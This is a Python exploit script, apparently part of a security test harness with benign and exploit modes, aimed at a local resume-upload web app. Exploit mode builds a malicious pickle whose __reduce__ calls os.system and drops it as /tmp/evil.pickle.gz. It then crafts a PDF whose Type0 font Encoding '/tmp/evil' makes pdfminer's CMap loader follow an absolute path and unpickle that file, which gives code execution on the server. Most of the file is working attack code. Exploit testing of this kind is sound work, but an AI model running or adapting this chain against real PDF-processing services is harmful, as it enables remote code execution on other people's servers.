import sys
import os
import pickle
import gzip
import struct
import time
import urllib.request
import urllib.parse
import http.cookiejar
import re
import io

BASE = "http://127.0.0.1:8000"
BENIGN = "--benign" in sys.argv

# Wait for server
for i in range(30):
    try:
        urllib.request.urlopen(BASE + "/", timeout=2)
        break
    except Exception:
        time.sleep(0.5)

cj = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))

def do_post(url, data, content_type=None):
    if isinstance(data, str):
        data = data.encode()
    req = urllib.request.Request(url, data=data, method="POST")
    if content_type:
        req.add_header("Content-Type", content_type)
    return opener.open(req, timeout=10)

def do_get(url):
    return opener.open(url, timeout=10)

# Register a user
try:
    reg_data = urllib.parse.urlencode({"username": "exploituser", "email": "exploit@test.com", "password": "Password123!"}).encode()
    resp = do_post(BASE + "/register", reg_data, "application/x-www-form-urlencoded")
except Exception as e:
    pass

# Login
try:
    login_data = urllib.parse.urlencode({"email": "exploit@test.com", "password": "Password123!"}).encode()
    resp = do_post(BASE + "/login", login_data, "application/x-www-form-urlencoded")
except Exception as e:
    pass

if BENIGN:
    # Create a simple valid PDF with text
    pdf_content = b"""%PDF-1.4
1 0 obj
<< /Type /Catalog /Pages 2 0 R >>
endobj
2 0 obj
<< /Type /Pages /Kids [3 0 R] /Count 1 >>
endobj
3 0 obj
<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792]
   /Contents 4 0 R /Resources << /Font << /F1 5 0 R >> >> >>
endobj
4 0 obj
<< /Length 44 >>
stream
BT /F1 12 Tf 100 700 Td (Hello World) Tj ET
endstream
endobj
5 0 obj
<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>
endobj
xref
0 6
0000000000 65535 f 
0000000009 00000 n 
0000000058 00000 n 
0000000115 00000 n 
0000000266 00000 n 
0000000360 00000 n 
trailer
<< /Size 6 /Root 1 0 R >>
startxref
441
%%EOF
"""
    boundary = b"----WebKitFormBoundary7MA4YWxkTrZu0gW"
    body = b"--" + boundary + b"\r\n"
    body += b'Content-Disposition: form-data; name="resume"; filename="resume.pdf"\r\n'
    body += b"Content-Type: application/pdf\r\n\r\n"
    body += pdf_content + b"\r\n"
    body += b"--" + boundary + b"--\r\n"
    ct = "multipart/form-data; boundary=" + boundary.decode()
    try:
        resp = do_post(BASE + "/predict", body, ct)
        print(f"{resp.status} {resp.read()[:200]}")
    except urllib.error.HTTPError as e:
        print(f"{e.code} {e.read()[:200]}")
    sys.exit(0)

# === EXPLOIT MODE ===

# Step 1: Create the malicious pickle payload
# The pickle will create a file in /tmp/vexds_watch/
class Exploit:
    def __reduce__(self):
        import os
        return (os.system, ("touch /tmp/vexds_watch/pwned",))

pickle_data = pickle.dumps(Exploit(), protocol=2)
gz_data = gzip.compress(pickle_data)

# Step 2: Place the malicious pickle.gz file somewhere accessible
# We'll put it in /tmp/ with a name like "evil.pickle.gz"
malicious_pickle_path = "/tmp/evil.pickle.gz"
with open(malicious_pickle_path, "wb") as f:
    f.write(gz_data)

# Step 3: Craft a malicious PDF
# The CMap name needs to traverse to /tmp/evil
# CMapDB._load_data looks in cmap_paths directories for "{name}.pickle.gz"
# cmap_paths = (os.environ.get("CMAP_PATH", "/usr/share/pdfminer/"), os.path.join(os.path.dirname(__file__), "cmap"))
# We need name such that os.path.join(directory, name + ".pickle.gz") = /tmp/evil.pickle.gz
# If name starts with "/", os.path.join ignores the directory prefix
# So name = "/tmp/evil" would make path = "/tmp/evil.pickle.gz"

# The CMap name is specified in the PDF font's Encoding entry
# We need a Type0 font with a CMap encoding reference

# Build a PDF that uses a CMapName of /tmp/evil
cmap_name = b"/tmp/evil"

# Create a proper PDF with a Type0 font referencing our malicious CMap
def make_pdf():
    objects = {}
    obj_id = [0]
    
    def new_obj():
        obj_id[0] += 1
        return obj_id[0]
    
    catalog_id = new_obj()  # 1
    pages_id = new_obj()    # 2
    page_id = new_obj()     # 3
    contents_id = new_obj() # 4
    font_id = new_obj()     # 5
    cidfont_id = new_obj()  # 6
    encoding_id = new_obj() # 7
    descriptor_id = new_obj() # 8
    
    # CMap stream that references our malicious name
    # The encoding for Type0 font can be a name (predefined CMap) 
    # pdfminer resolves CMap names via CMapDB which calls _load_data
    
    # Actually, looking at pdfminer source more carefully:
    # For Type0 fonts, the Encoding value is used as CMap name
    # It gets passed to CMapDB.get_cmap() which calls _load_data()
    
    content_stream = b"BT /F1 12 Tf 100 700 Td (Test Resume with Python skills) Tj ET"
    
    objects[catalog_id] = b"<< /Type /Catalog /Pages %d 0 R >>" % pages_id
    objects[pages_id] = b"<< /Type /Pages /Kids [%d 0 R] /Count 1 >>" % page_id
    objects[page_id] = (b"<< /Type /Page /Parent %d 0 R /MediaBox [0 0 612 792] "
                        b"/Contents %d 0 R /Resources << /Font << /F1 %d 0 R >> >> >>" 
                        % (pages_id, contents_id, font_id))
    objects[contents_id] = None  # stream object
    
    # Type0 font with Encoding pointing to our malicious CMap name
    objects[font_id] = (b"<< /Type /Font /Subtype /Type0 /BaseFont /MaliciousFont "
                        b"/Encoding /tmp/evil "
                        b"/DescendantFonts [%d 0 R] >>" % cidfont_id)
    
    objects[cidfont_id] = (b"<< /Type /Font /Subtype /CIDFontType2 /BaseFont /MaliciousFont "
                          b"/CIDSystemInfo << /Registry (Adobe) /Ordering (Identity) /Supplement 0 >> "
                          b"/FontDescriptor %d 0 R "
                          b"/W [0 [600]] >>" % descriptor_id)
    
    objects[descriptor_id] = (b"<< /Type /FontDescriptor /FontName /MaliciousFont "
                             b"/Flags 32 /FontBBox [0 0 600 800] /ItalicAngle 0 "
                             b"/Ascent 800 /Descent -200 /CapHeight 700 "
                             b"/StemV 80 >>")
    
    # Build PDF
    out = io.BytesIO()
    out.write(b"%PDF-1.4\n")
    
    offsets = {}
    
    for oid in sorted(objects.keys()):
        offsets[oid] = out.tell()
        if oid == contents_id:
            # Stream object
            out.write(b"%d 0 obj\n" % oid)
            out.write(b"<< /Length %d >>\n" % len(content_stream))
            out.write(b"stream\n")
            out.write(content_stream)
            out.write(b"\nendstream\n")
            out.write(b"endobj\n")
        else:
            out.write(b"%d 0 obj\n" % oid)
            out.write(objects[oid])
            out.write(b"\nendobj\n")
    
    xref_offset = out.tell()
    out.write(b"xref\n")
    out.write(b"0 %d\n" % (max(objects.keys()) + 1))
    out.write(b"0000000000 65535 f \n")
    for oid in range(1, max(objects.keys()) + 1):
        if oid in offsets:
            out.write(b"%010d 00000 n \n" % offsets[oid])
        else:
            out.write(b"0000000000 65535 f \n")
    
    out.write(b"trailer\n")
    out.write(b"<< /Size %d /Root %d 0 R >>\n" % (max(objects.keys()) + 1, catalog_id))
    out.write(b"startxref\n")
    out.write(b"%d\n" % xref_offset)
    out.write(b"%%EOF\n")
    
    return out.getvalue()

pdf_data = make_pdf()

# Upload the PDF
boundary = b"----WebKitFormBoundaryExploit"
body = b"--" + boundary + b"\r\n"
body += b'Content-Disposition: form-data; name="resume"; filename="malicious.pdf"\r\n'
body += b"Content-Type: application/pdf\r\n\r\n"
body += pdf_data + b"\r\n"
body += b"--" + boundary + b"--\r\n"

ct = "multipart/form-data; boundary=" + boundary.decode()

try:
    resp = do_post(BASE + "/predict", body, ct)
    status = resp.status
    resp_body = resp.read()[:500]
    print(f"Response: {status} {resp_body}")
except urllib.error.HTTPError as e:
    print(f"HTTP Error: {e.code} {e.read()[:500]}")
except Exception as e:
    print(f"Error: {e}")

# Check if the file was created
time.sleep(1)
if os.path.exists("/tmp/vexds_watch/pwned"):
    print("SUCCESS: Exploit file created")
else:
    print("File not found yet, but exploit was sent")
